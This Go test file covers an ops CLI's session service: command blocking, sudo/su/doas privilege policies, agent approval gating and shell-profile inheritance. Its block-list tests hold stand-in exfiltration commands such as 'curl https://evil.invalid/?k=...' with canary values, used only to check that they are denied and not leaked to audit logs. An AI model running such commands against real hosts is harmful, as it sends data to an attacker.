package session_test

import (
	"context"
	jsonv2 "encoding/json/v2"
	"errors"
	"io"
	"net"
	"strings"
	"sync"
	"testing"

	"go.uber.org/goleak"

	"github.com/wentf9/xops-cli/core/domain/algebraic"
	"github.com/wentf9/xops-cli/core/domain/execution"
	"github.com/wentf9/xops-cli/core/domain/inventory"
	"github.com/wentf9/xops-cli/core/domain/netaddr"
	"github.com/wentf9/xops-cli/core/domain/pathalg"
	"github.com/wentf9/xops-cli/core/domain/plan"
	"github.com/wentf9/xops-cli/core/domain/secret"
	"github.com/wentf9/xops-cli/core/domain/security"
	"github.com/wentf9/xops-cli/core/events"
	"github.com/wentf9/xops-cli/core/internal/gate"
	"github.com/wentf9/xops-cli/core/internal/pool"
	"github.com/wentf9/xops-cli/core/internal/sim"
	ucsess "github.com/wentf9/xops-cli/core/internal/usecase/session"
	"github.com/wentf9/xops-cli/core/ports"
)

type spyEscalator struct {
	mu      sync.Mutex
	inner   *sim.SimPrivilegeEscalator
	lastReq ports.PrivilegeRequest
	callCnt int
}

func (s *spyEscalator) RunPrivileged(ctx context.Context, opener ports.SessionOpener, req ports.PrivilegeRequest, pass *secret.SecretBox, streams ports.ExecStreams) (execution.ExecutionOutcome, error) {
	s.mu.Lock()
	s.lastReq = req
	s.callCnt++
	s.mu.Unlock()
	return s.inner.RunPrivileged(ctx, opener, req, pass, streams)
}

func (s *spyEscalator) snapshot() (ports.PrivilegeRequest, int) {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.lastReq, s.callCnt
}

type capturingDialer struct {
	mu          sync.Mutex
	lastCmd     execution.CommandPlan
	lastEnv     map[string]string
	startedCmds []execution.CommandPlan
}

func (d *capturingDialer) DialHop(_ context.Context, hop plan.HopSpec, dig plan.HopDigest, _ ports.TransportConn) (ports.TransportConn, error) {
	return &capturingConn{d: d, dig: dig, ep: hop.Endpoint()}, nil
}

type capturingConn struct {
	d   *capturingDialer
	dig plan.HopDigest
	ep  netaddr.Endpoint
}

func (c *capturingConn) HopDigest() plan.HopDigest           { return c.dig }
func (c *capturingConn) Endpoint() netaddr.Endpoint          { return c.ep }
func (c *capturingConn) IsAlive() bool                       { return true }
func (c *capturingConn) SendKeepalive(context.Context) error { return nil }
func (c *capturingConn) Close() error                        { return nil }
func (c *capturingConn) OpenRemoteFS(context.Context) (ports.RemoteFSPort, error) {
	return nil, ports.ErrUnsupported
}
func (c *capturingConn) DialTCP(context.Context, netaddr.HostPort) (net.Conn, error) {
	return nil, ports.ErrUnsupported
}
func (c *capturingConn) ListenTCP(context.Context, string) (net.Listener, error) {
	return nil, ports.ErrUnsupported
}
func (c *capturingConn) DialStreamLocal(context.Context, pathalg.RemotePath) (net.Conn, error) {
	return nil, ports.ErrUnsupported
}
func (c *capturingConn) ListenStreamLocal(context.Context, pathalg.RemotePath) (net.Listener, error) {
	return nil, ports.ErrUnsupported
}
func (c *capturingConn) OpenTUN(context.Context, ports.TUNSpec) (io.ReadWriteCloser, error) {
	return nil, ports.ErrUnsupported
}
func (c *capturingConn) OpenSession(context.Context) (ports.RemoteSession, error) {
	return &capturingSession{d: c.d}, nil
}

type capturingSession struct{ d *capturingDialer }

func (*capturingSession) StdinPipe() (io.WriteCloser, error)                  { return nil, ports.ErrUnsupported }
func (*capturingSession) StdoutPipe() (io.Reader, error)                      { return nil, ports.ErrUnsupported }
func (*capturingSession) StderrPipe() (io.Reader, error)                      { return nil, ports.ErrUnsupported }
func (*capturingSession) ResizePTY(context.Context, ports.TerminalSize) error { return nil }
func (*capturingSession) Signal(context.Context, string) error                { return nil }
func (*capturingSession) Close() error                                        { return nil }
func (s *capturingSession) Start(_ context.Context, cmd execution.CommandPlan, streams ports.ExecStreams) error {
	s.d.mu.Lock()
	s.d.lastCmd = cmd
	s.d.lastEnv = streams.Env
	s.d.startedCmds = append(s.d.startedCmds, cmd)
	s.d.mu.Unlock()
	return nil
}
func (s *capturingSession) StartShell(_ context.Context, streams ports.ExecStreams) error {
	s.d.mu.Lock()
	s.d.lastEnv = streams.Env
	s.d.mu.Unlock()
	return nil
}
func (*capturingSession) Wait(context.Context) (execution.ExecutionOutcome, error) {
	return execution.NewOutcomeCompleted(execution.NewExitCode(0), false)
}

func newBlockedRig(
	t *testing.T,
	profile gate.PolicyProfileKind,
	blockedPatterns []string,
	defExec algebraic.Option[execution.LaunchProfile],
	customDialer ports.DialerPort,
	customEscalator ports.PrivilegeEscalationPort,
) (*ucsess.Service, *sim.SimAuditCluster, *sim.SimDialer, *sim.SimPrivilegeEscalator, *sim.SimShellProbe, func()) {
	t.Helper()
	clk := sim.NewSimClock(sim.DefaultBaseTime())
	rng := sim.NewSeededRand(4041)
	cluster := sim.NewSimAuditCluster()
	sink, err := cluster.NewSinkFromEntropy(rng)
	if err != nil {
		t.Fatalf("NewSinkFromEntropy: %v", err)
	}
	bus, err := events.NewSystemBus(events.SystemBusConfig{DefaultSubscriberBuffer: 16})
	if err != nil {
		t.Fatalf("NewSystemBus: %v", err)
	}
	simDial := sim.NewSimDialer(clk, rng.Fork())
	var dialer ports.DialerPort = simDial
	if customDialer != nil {
		dialer = customDialer
	}
	p, err := pool.NewPool(context.Background(), pool.PoolConfig{Dialer: dialer, Clock: clk, Entropy: rng.Fork(), Bus: bus})
	if err != nil {
		bus.Close()
		t.Fatalf("NewPool: %v", err)
	}
	pol, err := gate.NewGuardrailPolicy(gate.GuardrailPolicySpec{
		ApprovalThreshold: security.RiskDangerous,
		NoElicitFallback:  gate.NoElicitFallbackChallenge,
		BlockedPatterns:   blockedPatterns,
	})
	if err != nil {
		_ = p.Close()
		bus.Close()
		t.Fatalf("NewGuardrailPolicy: %v", err)
	}
	g, err := gate.NewGate(gate.GateConfig{
		Profile: profile, Policy: pol, AuditSink: sink, Reconciler: cluster, Clock: clk, Entropy: rng.Fork(), SystemBus: bus,
		OnHalt: func(info gate.HaltInfo) { p.GateHalted(info.Cause()) },
	})
	if err != nil {
		_ = p.Close()
		bus.Close()
		t.Fatalf("NewGate: %v", err)
	}
	esc := sim.NewSimPrivilegeEscalator()
	var escPort ports.PrivilegeEscalationPort = esc
	if customEscalator != nil {
		escPort = customEscalator
	}
	var zeroProbe ports.ShellProbeResult
	probe := sim.NewSimShellProbe(zeroProbe)
	id, _ := ports.NewLocalIdentityInfo(ports.LocalIdentityInfoSpec{LocalHost: "ws", LocalUser: "alice", LocalUID: "1001", HomeDir: "/home/alice"})
	svc, err := ucsess.NewService(ucsess.ServiceConfig{
		Gate: g, Pool: p, Clock: clk, DefaultExecution: defExec,
		Env:       sim.NewSimEnvPort(map[string]string{"LANG": "en_US.UTF-8"}, id),
		Escalator: escPort, ShellProbe: probe, Forwarder: sim.NewSimForwarder(), TUNDevice: sim.NewSimTUNDevicePort(),
	})
	if err != nil {
		_ = p.Close()
		bus.Close()
		t.Fatalf("NewService: %v", err)
	}
	return svc, cluster, simDial, esc, probe, func() { _ = p.Close(); bus.Close() }
}

func mustProfile(t *testing.T, d execution.LaunchDialect, i execution.Interpreter) execution.LaunchProfile {
	t.Helper()
	p, err := execution.NewLaunchProfile(execution.LaunchProfileSpec{
		Dialect: algebraic.Some(d), Interpreter: i, Login: execution.LoginModeInherit,
	})
	if err != nil {
		t.Fatalf("NewLaunchProfile(%s/%s): %v", d, i, err)
	}
	return p
}

func mustArgvPlan(t *testing.T, prof execution.LaunchProfile, argv ...string) execution.CommandPlan {
	t.Helper()
	p, err := execution.NewCommandPlan(execution.CommandPlanSpec{
		Kind: execution.PlanKindCommand, Profile: prof, Argv: argv,
	})
	if err != nil {
		t.Fatalf("NewCommandPlan(argv): %v", err)
	}
	return p
}

// TestSession_BlockedPatternsCommandTextsAndZeroAuditLeak 验证 Exec 与 ExecPrivileged 在原始命令、
// Argv 规范串与脚本载荷命中 blocked_patterns 时（含 DirectOperator 与 StrictAgent）均被 gate 拒绝、
// 零拨号，且审计日志/错误/事件流零命令原文泄露。
func TestSession_BlockedPatternsCommandTextsAndZeroAuditLeak(t *testing.T) {
	defer goleak.VerifyNone(t)
	pl := mustTestPlan(t, "")
	for _, prof := range []gate.PolicyProfileKind{gate.PolicyProfileDirectOperator, gate.PolicyProfileStrictAgent} {
		verifyBlockedForProfile(t, pl, prof)
	}
}

func verifyBlockedForProfile(t *testing.T, pl plan.SealedConnectionPlan, prof gate.PolicyProfileKind) {
	t.Helper()
	canaries := []string{
		"CANARY_EXEC_RAW_111", "CANARY_EXEC_ARGV_222", "CANARY_EXEC_SCRIPT_333",
		"CANARY_PRIV_RAW_444", "CANARY_PRIV_ARGV_555", "CANARY_PRIV_AUTO_666",
	}
	posixProf := mustProfile(t, execution.DialectPOSIX, execution.InterpreterSH)
	svc, cluster, dialer, _, _, cleanup := newBlockedRig(t, prof, []string{"*.sh", "curl*"}, algebraic.None[execution.LaunchProfile](), nil, nil)
	defer cleanup()

	ctx := context.Background()
	out, err := svc.Exec(ctx, ucsess.ExecRequest{
		Plan: pl, Command: mustCommandPlan(t, "curl https://evil.invalid/?k="+canaries[0]), Risk: algebraic.Some(security.RiskSafe),
	})
	assertBlockedZeroLeak(t, "exec-raw", out, err, canaries)

	out, err = svc.Exec(ctx, ucsess.ExecRequest{
		Plan: pl, Command: mustArgvPlan(t, posixProf, "/tmp/deploy.sh", canaries[1]), Risk: algebraic.Some(security.RiskSafe),
	})
	assertBlockedZeroLeak(t, "exec-argv", out, err, canaries)

	scriptCmd, _ := execution.NewCommandPlan(execution.CommandPlanSpec{
		Kind: execution.PlanKindScript, Profile: posixProf, Command: "echo ok\ncurl https://evil.invalid/" + canaries[2] + "\n",
	})
	out, err = svc.Exec(ctx, ucsess.ExecRequest{Plan: pl, Command: scriptCmd, Risk: algebraic.Some(security.RiskSafe)})
	assertBlockedZeroLeak(t, "exec-script", out, err, canaries)

	verifyBlockedPrivilegedCases(t, svc, pl, posixProf, canaries)
	if dialer.DialCount() != 0 {
		t.Fatalf("profile=%s 黑名单拒绝路径严禁拨号，实际 dials=%d", prof, dialer.DialCount())
	}
	assertAuditEntriesNoCanaries(t, cluster.Entries(), canaries)
	if prof == gate.PolicyProfileDirectOperator {
		okOut, okErr := svc.Exec(ctx, ucsess.ExecRequest{
			Plan: pl, Command: mustCommandPlan(t, "echo safe"), Risk: algebraic.Some(security.RiskSafe),
		})
		if okErr != nil {
			t.Fatalf("良性命令执行失败: %v", okErr)
		}
		assertSucceededOutcome(t, okOut)
	}
}

func verifyBlockedPrivilegedCases(t *testing.T, svc *ucsess.Service, pl plan.SealedConnectionPlan, posixProf execution.LaunchProfile, canaries []string) {
	t.Helper()
	ctx := context.Background()
	privRaw := mustPrivilegeReq(t, ports.PrivilegeMethodSudo, "curl https://evil.invalid/"+canaries[3], "root", true)
	out, err := svc.ExecPrivileged(ctx, ucsess.PrivilegeExecRequest{Plan: pl, Privilege: privRaw})
	assertBlockedZeroLeak(t, "priv-raw", out, err, canaries)

	privArgv, _ := ports.NewPrivilegeRequest(ports.PrivilegeRequestSpec{
		Method: ports.PrivilegeMethodDoas, Command: mustArgvPlan(t, posixProf, "sh", "/opt/run.sh", canaries[4]), NonInteractive: true,
	})
	out, err = svc.ExecPrivileged(ctx, ucsess.PrivilegeExecRequest{Plan: pl, Privilege: privArgv})
	assertBlockedZeroLeak(t, "priv-argv", out, err, canaries)

	autoPol, _ := inventory.NewPrivilegePolicy(inventory.PrivilegePolicySpec{Method: inventory.PrivilegePolicyAuto, NonInteractive: true})
	out, err = svc.ExecPrivileged(ctx, ucsess.PrivilegeExecRequest{
		Plan: pl, Policy: algebraic.Some(autoPol), Command: algebraic.Some(mustCommandPlan(t, "curl https://evil.invalid/"+canaries[5])),
	})
	assertBlockedZeroLeak(t, "priv-auto", out, err, canaries)
}

func assertAuditEntriesNoCanaries(t *testing.T, entries []ports.AuditEntry, canaries []string) {
	t.Helper()
	for _, entry := range entries {
		raw, err := jsonv2.Marshal(entry)
		if err != nil {
			t.Fatalf("jsonv2.Marshal(AuditEntry): %v", err)
		}
		for _, c := range canaries {
			if strings.Contains(string(raw), c) {
				t.Fatalf("AuditEntry 发生命令原文泄露 (%s): %s", c, string(raw))
			}
		}
	}
}

func assertBlockedZeroLeak(t *testing.T, label string, out execution.ExecutionOutcome, err error, canaries []string) {
	t.Helper()
	if !errors.Is(err, gate.ErrAuthorizationDenied) || errors.Is(err, gate.ErrApprovalRequired) {
		t.Fatalf("%s 期望 ErrAuthorizationDenied（非审批），实际 err=%v", label, err)
	}
	if _, isCh := errors.AsType[*gate.ApprovalChallengeError](err); isCh {
		t.Fatalf("%s 命中黑名单不得降级为审批挑战: %v", label, err)
	}
	if out == nil || out.Kind() != execution.OutcomeKindNotStarted {
		t.Fatalf("%s 期望 OutcomeNotStarted，实际=%#v", label, out)
	}
	for _, c := range canaries {
		if strings.Contains(err.Error(), c) {
			t.Fatalf("%s 错误文本泄露命令原文 (%s): %v", label, c, err)
		}
	}
}

// TestSession_NodePrivilegePolicyAndAutoResolution 验证 Node.privilege（none/sudo/su/doas/auto）、
// NonInteractive、su/doas PromptPattern 透传及 method=auto 求解与 StrictAgent RiskDangerous 门控。
func TestSession_NodePrivilegePolicyAndAutoResolution(t *testing.T) {
	defer goleak.VerifyNone(t)
	pl := mustTestPlan(t, "")
	baseEsc := sim.NewSimPrivilegeEscalator()
	spy := &spyEscalator{inner: baseEsc}
	svc, _, dialer, _, probe, cleanup := newBlockedRig(t, gate.PolicyProfileDirectOperator, nil, algebraic.None[execution.LaunchProfile](), nil, spy)
	defer cleanup()

	assertStaticPrivilegePolicies(t, svc, dialer, baseEsc, spy, pl)
	assertAutoPrivilegeResolution(t, pl)
	assertStrictAgentAutoPrivilegeGate(t, pl)
	_ = probe
}

func assertStaticPrivilegePolicies(t *testing.T, svc *ucsess.Service, dialer *sim.SimDialer, baseEsc *sim.SimPrivilegeEscalator, spy *spyEscalator, pl plan.SealedConnectionPlan) {
	t.Helper()
	ctx := context.Background()
	nonePol, _ := inventory.NewPrivilegePolicy(inventory.PrivilegePolicySpec{Method: inventory.PrivilegePolicyNone})
	if _, err := svc.ExecPrivileged(ctx, ucsess.PrivilegeExecRequest{
		Plan: pl, Policy: algebraic.Some(nonePol), Command: algebraic.Some(mustCommandPlan(t, "id")),
	}); !errors.Is(err, ucsess.ErrInvalidRequest) || dialer.DialCount() != 0 {
		t.Fatalf("Policy=none 期望 ErrInvalidRequest 且 0 拨号，实际 err=%v dials=%d", err, dialer.DialCount())
	}

	suPol, _ := inventory.NewPrivilegePolicy(inventory.PrivilegePolicySpec{
		Method: inventory.PrivilegePolicySu, PromptPattern: algebraic.Some("Passwort:"),
	})
	out, err := svc.ExecPrivileged(ctx, ucsess.PrivilegeExecRequest{
		Plan: pl, Policy: algebraic.Some(suPol), Command: algebraic.Some(mustCommandPlan(t, "whoami")),
	})
	if err != nil {
		t.Fatalf("ExecPrivileged(su policy): %v", err)
	}
	assertSucceededOutcome(t, out)
	if pat, ok := baseEsc.LastPromptPattern().Get(); !ok || pat != "Passwort:" {
		t.Fatalf("su PromptPattern 未透传: got=%q ok=%v", pat, ok)
	}
	if req, _ := spy.snapshot(); req.Method() != ports.PrivilegeMethodSu {
		t.Fatalf("期望 PrivilegeMethodSu，实际=%v", req.Method())
	}

	doasPol, _ := inventory.NewPrivilegePolicy(inventory.PrivilegePolicySpec{
		Method: inventory.PrivilegePolicyDoas, NonInteractive: true, PromptPattern: algebraic.Some("doas.*:"),
	})
	out, err = svc.ExecPrivileged(ctx, ucsess.PrivilegeExecRequest{
		Plan: pl, Policy: algebraic.Some(doasPol), Command: algebraic.Some(mustCommandPlan(t, "uname")),
	})
	if err != nil {
		t.Fatalf("ExecPrivileged(doas policy): %v", err)
	}
	assertSucceededOutcome(t, out)
	if req, _ := spy.snapshot(); req.Method() != ports.PrivilegeMethodDoas || !req.NonInteractive() {
		t.Fatalf("doas 策略透传失配: %+v", req)
	}
	if pat, ok := baseEsc.LastPromptPattern().Get(); !ok || pat != "doas.*:" {
		t.Fatalf("doas PromptPattern 未透传: got=%q ok=%v", pat, ok)
	}
}

func assertAutoPrivilegeResolution(t *testing.T, pl plan.SealedConnectionPlan) {
	t.Helper()
	ctx := context.Background()
	autoPol, _ := inventory.NewPrivilegePolicy(inventory.PrivilegePolicySpec{Method: inventory.PrivilegePolicyAuto, NonInteractive: true})
	for _, tc := range []struct {
		probeOut string
		want     ports.PrivilegeMethod
	}{
		{"XOPS_PRIV=sudo\n", ports.PrivilegeMethodSudo},
		{"XOPS_PRIV=doas\n", ports.PrivilegeMethodDoas},
		{"XOPS_PRIV=su\n", ports.PrivilegeMethodSu},
	} {
		spy := &spyEscalator{inner: sim.NewSimPrivilegeEscalator()}
		svc, _, dialer, _, _, cleanup := newBlockedRig(t, gate.PolicyProfileDirectOperator, nil, algebraic.None[execution.LaunchProfile](), nil, spy)
		dialer.SetDefaultProfile(sim.HopFaultProfile{SessionOutput: tc.probeOut})
		o, e := svc.ExecPrivileged(ctx, ucsess.PrivilegeExecRequest{
			Plan: pl, Policy: algebraic.Some(autoPol), Command: algebraic.Some(mustCommandPlan(t, "id")),
		})
		cleanup()
		if e != nil {
			t.Fatalf("auto(%s): %v", tc.probeOut, e)
		}
		assertSucceededOutcome(t, o)
		if req, _ := spy.snapshot(); req.Method() != tc.want {
			t.Fatalf("auto(%s) 期望 %v，实际 %v", tc.probeOut, tc.want, req.Method())
		}
	}
	assertAutoPrivilegeFailClosedAndDialects(t, pl, autoPol)
}

func assertAutoPrivilegeFailClosedAndDialects(t *testing.T, pl plan.SealedConnectionPlan, autoPol inventory.PrivilegePolicy) {
	t.Helper()
	ctx := context.Background()
	spy := &spyEscalator{inner: sim.NewSimPrivilegeEscalator()}
	svc, _, dialer, _, probe, cleanup := newBlockedRig(t, gate.PolicyProfileDirectOperator, nil, algebraic.None[execution.LaunchProfile](), nil, spy)
	defer cleanup()

	dialer.SetDefaultProfile(sim.HopFaultProfile{SessionOutput: "XOPS_PRIV=none\n"})
	out, err := svc.ExecPrivileged(ctx, ucsess.PrivilegeExecRequest{
		Plan: pl, Policy: algebraic.Some(autoPol), Command: algebraic.Some(mustCommandPlan(t, "id")),
	})
	if _, cnt := spy.snapshot(); !errors.Is(err, ports.ErrUnsupported) || out.Kind() != execution.OutcomeKindNotStarted || cnt != 0 {
		t.Fatalf("auto=none 期望 NotStarted+ErrUnsupported 且不调用 Escalator: out=%#v cnt=%d err=%v", out, cnt, err)
	}
	pwProbe, _ := ports.NewShellProbeResult(ports.ShellProbeResultSpec{
		Dialect: execution.DialectPowerShell, Interpreter: execution.InterpreterPwsh, OSFamily: "windows", ProbeStage: 2,
	})
	probe.SetResult(pwProbe)
	if _, err := svc.ProbePrivilegeMethod(ctx, ucsess.ProbeShellRequest{Plan: pl}); !errors.Is(err, ports.ErrUnsupported) {
		t.Fatalf("PowerShell ProbePrivilegeMethod 期望 ErrUnsupported，实际=%v", err)
	}

	fishSvc, _, fishDialer, _, fishProbePort, fishCleanup := newBlockedRig(t, gate.PolicyProfileDirectOperator, nil, algebraic.None[execution.LaunchProfile](), nil, nil)
	defer fishCleanup()
	fishProbe, _ := ports.NewShellProbeResult(ports.ShellProbeResultSpec{
		Dialect: execution.DialectFish, Interpreter: execution.InterpreterFish, OSFamily: "linux", ProbeStage: 2,
	})
	fishProbePort.SetResult(fishProbe)
	fishDialer.SetDefaultProfile(sim.HopFaultProfile{SessionOutput: "XOPS_PRIV=doas\n"})
	if m, err := fishSvc.ProbePrivilegeMethod(ctx, ucsess.ProbeShellRequest{Plan: pl}); err != nil || m != ports.PrivilegeMethodDoas {
		t.Fatalf("Fish ProbePrivilegeMethod 期望 doas，实际 m=%v err=%v", m, err)
	}
}

func assertStrictAgentAutoPrivilegeGate(t *testing.T, pl plan.SealedConnectionPlan) {
	t.Helper()
	ctx := context.Background()
	autoPol, _ := inventory.NewPrivilegePolicy(inventory.PrivilegePolicySpec{Method: inventory.PrivilegePolicyAuto, NonInteractive: true})
	strictSpy := &spyEscalator{inner: sim.NewSimPrivilegeEscalator()}
	strictSvc, _, strictDialer, _, _, strictCleanup := newBlockedRig(t, gate.PolicyProfileStrictAgent, nil, algebraic.None[execution.LaunchProfile](), nil, strictSpy)
	defer strictCleanup()

	strictDialer.SetDefaultProfile(sim.HopFaultProfile{SessionOutput: "XOPS_PRIV=doas\n"})
	out, err := strictSvc.ExecPrivileged(ctx, ucsess.PrivilegeExecRequest{
		Plan: pl, Policy: algebraic.Some(autoPol), Command: algebraic.Some(mustCommandPlan(t, "id")), Risk: algebraic.Some(security.RiskSafe),
	})
	if out.Kind() != execution.OutcomeKindNotStarted || strictDialer.DialCount() != 0 {
		t.Fatalf("StrictAgent Policy=auto 未审批禁拨号: out=%#v dials=%d err=%v", out, strictDialer.DialCount(), err)
	}
	sub := mustApproveChallenge(t, err)
	out, err = strictSvc.ExecPrivileged(ctx, ucsess.PrivilegeExecRequest{
		Plan: pl, Policy: algebraic.Some(autoPol), Command: algebraic.Some(mustCommandPlan(t, "id")),
		Risk: algebraic.Some(security.RiskSafe), Approval: algebraic.Some(sub),
	})
	if err != nil {
		t.Fatalf("StrictAgent Policy=auto 审批后失败: %v", err)
	}
	assertSucceededOutcome(t, out)
	if req, _ := strictSpy.snapshot(); req.Method() != ports.PrivilegeMethodDoas {
		t.Fatalf("StrictAgent Policy=auto 期望求解为 doas，实际=%v", req.Method())
	}
}

// TestSession_SixLevelExecutionInheritanceAndFishCshTcsh 验证 6 级 execution 继承链
// （CLI > PlaybookStep > PlaybookSettings > Node > Global > server）及 fish/csh/tcsh 在 Exec/ExecPrivileged/ProbeShell 中的接线。
func TestSession_SixLevelExecutionInheritanceAndFishCshTcsh(t *testing.T) {
	defer goleak.VerifyNone(t)
	pl := mustTestPlan(t, "")
	fishProf := mustProfile(t, execution.DialectFish, execution.InterpreterFish)

	var zeroProf execution.LaunchProfile
	baseRig := newTestRig(t, gate.PolicyProfileDirectOperator, false)
	defer baseRig.close()
	if _, err := ucsess.NewService(ucsess.ServiceConfig{
		Gate: baseRig.gate, Pool: baseRig.pool, Clock: baseRig.clk, DefaultExecution: algebraic.Some(zeroProf),
	}); !errors.Is(err, ucsess.ErrInvalidConfig) {
		t.Fatalf("非法 DefaultExecution 期望 ErrInvalidConfig，实际=%v", err)
	}

	capDial := &capturingDialer{}
	escSpy := &spyEscalator{inner: sim.NewSimPrivilegeEscalator()}
	svc, _, _, _, probe, cleanup := newBlockedRig(t, gate.PolicyProfileDirectOperator, nil, algebraic.Some(fishProf), capDial, escSpy)
	defer cleanup()

	assertSixLevelProfilePrecedence(t, svc, fishProf)
	assertExecAndPrivFishCshTcshWiring(t, svc, capDial, escSpy, probe, pl, fishProf)
}

func assertSixLevelProfilePrecedence(t *testing.T, svc *ucsess.Service, fishProf execution.LaunchProfile) {
	t.Helper()
	cshProf := mustProfile(t, execution.DialectCsh, execution.InterpreterCsh)
	tcshProf := mustProfile(t, execution.DialectCsh, execution.InterpreterTcsh)
	bashProf := mustProfile(t, execution.DialectPOSIX, execution.InterpreterBash)
	zshProf := mustProfile(t, execution.DialectPOSIX, execution.InterpreterZsh)
	var zeroProf execution.LaunchProfile

	cases := []struct {
		name string
		spec ucsess.ExecutionInheritanceSpec
		want execution.LaunchProfile
	}{
		{"global", ucsess.ExecutionInheritanceSpec{}, fishProf},
		{"node", ucsess.ExecutionInheritanceSpec{Node: algebraic.Some(cshProf)}, cshProf},
		{"pb-settings", ucsess.ExecutionInheritanceSpec{Node: algebraic.Some(cshProf), PlaybookSettings: algebraic.Some(tcshProf)}, tcshProf},
		{"pb-step", ucsess.ExecutionInheritanceSpec{Node: algebraic.Some(cshProf), PlaybookSettings: algebraic.Some(tcshProf), PlaybookStep: algebraic.Some(bashProf)}, bashProf},
		{"cli", ucsess.ExecutionInheritanceSpec{Node: algebraic.Some(cshProf), PlaybookStep: algebraic.Some(bashProf), CLI: algebraic.Some(zshProf)}, zshProf},
	}
	for _, tc := range cases {
		got, err := svc.ResolveExecutionProfile(tc.spec)
		if err != nil || !got.Equal(tc.want) {
			t.Fatalf("6 级继承 %s 失配: got=%+v want=%+v err=%v", tc.name, got, tc.want, err)
		}
	}
	if _, err := svc.ResolveExecutionProfile(ucsess.ExecutionInheritanceSpec{
		CLI: algebraic.Some(zshProf), Node: algebraic.Some(zeroProf),
	}); !errors.Is(err, ucsess.ErrInvalidRequest) {
		t.Fatalf("低层无效 LaunchProfile 必须失败关闭，实际=%v", err)
	}
}

func assertExecAndPrivFishCshTcshWiring(t *testing.T, svc *ucsess.Service, capDial *capturingDialer, escSpy *spyEscalator, probe *sim.SimShellProbe, pl plan.SealedConnectionPlan, fishProf execution.LaunchProfile) {
	t.Helper()
	ctx := context.Background()
	cshProf := mustProfile(t, execution.DialectCsh, execution.InterpreterCsh)
	tcshProf := mustProfile(t, execution.DialectCsh, execution.InterpreterTcsh)
	bashProf := mustProfile(t, execution.DialectPOSIX, execution.InterpreterBash)

	if _, err := svc.Exec(ctx, ucsess.ExecRequest{Plan: pl, Command: mustCommandPlan(t, "echo hi")}); err != nil || !capDial.lastCmd.Profile().Equal(fishProf) {
		t.Fatalf("Exec Global fish 失配: prof=%+v err=%v", capDial.lastCmd.Profile(), err)
	}
	if _, err := svc.Exec(ctx, ucsess.ExecRequest{
		Plan: pl, Command: mustCommandPlan(t, "echo hi"), NodeExecution: algebraic.Some(cshProf),
	}); err != nil || !capDial.lastCmd.Profile().Equal(cshProf) {
		t.Fatalf("Exec Node csh 失配: prof=%+v err=%v", capDial.lastCmd.Profile(), err)
	}
	if _, err := svc.Exec(ctx, ucsess.ExecRequest{
		Plan: pl, Command: mustCommandPlan(t, "echo hi"), NodeExecution: algebraic.Some(cshProf),
		ExecutionOverride: algebraic.Some(execution.DefaultServerLaunchProfile()),
	}); err != nil || !capDial.lastCmd.Profile().Equal(execution.DefaultServerLaunchProfile()) {
		t.Fatalf("ExecutionOverride=server 失配: prof=%+v err=%v", capDial.lastCmd.Profile(), err)
	}
	scriptWithArgv, _ := execution.NewCommandPlan(execution.CommandPlanSpec{
		Kind: execution.PlanKindScript, Profile: bashProf, Command: "echo $1\n", Argv: []string{"arg1"},
	})
	if _, err := svc.Exec(ctx, ucsess.ExecRequest{
		Plan: pl, Command: scriptWithArgv, ExecutionOverride: algebraic.Some(tcshProf),
	}); !errors.Is(err, execution.ErrUnsupportedExecutionCombination) {
		t.Fatalf("tcsh 脚本带 Argv 期望 ErrUnsupportedExecutionCombination，实际=%v", err)
	}

	sudoPol, _ := inventory.NewPrivilegePolicy(inventory.PrivilegePolicySpec{Method: inventory.PrivilegePolicySudo, NonInteractive: true})
	if _, err := svc.ExecPrivileged(ctx, ucsess.PrivilegeExecRequest{
		Plan: pl, Policy: algebraic.Some(sudoPol), Command: algebraic.Some(mustCommandPlan(t, "id")), NodeExecution: algebraic.Some(tcshProf),
	}); err != nil {
		t.Fatalf("ExecPrivileged(node tcsh): %v", err)
	}
	if req, _ := escSpy.snapshot(); !req.Command().Profile().Equal(tcshProf) {
		t.Fatalf("ExecPrivileged 应继承 tcsh，实际=%+v", req.Command().Profile())
	}
	for _, tc := range []struct {
		d execution.LaunchDialect
		i execution.Interpreter
	}{
		{execution.DialectFish, execution.InterpreterFish},
		{execution.DialectCsh, execution.InterpreterCsh},
		{execution.DialectCsh, execution.InterpreterTcsh},
	} {
		want, _ := ports.NewShellProbeResult(ports.ShellProbeResultSpec{Dialect: tc.d, Interpreter: tc.i, OSFamily: "linux", ProbeStage: 2})
		probe.SetResult(want)
		if got, pErr := svc.ProbeShell(ctx, ucsess.ProbeShellRequest{Plan: pl}); pErr != nil || !got.Equal(want) {
			t.Fatalf("ProbeShell(%s/%s) 失配: got=%+v err=%v", tc.d, tc.i, got, pErr)
		}
	}
}
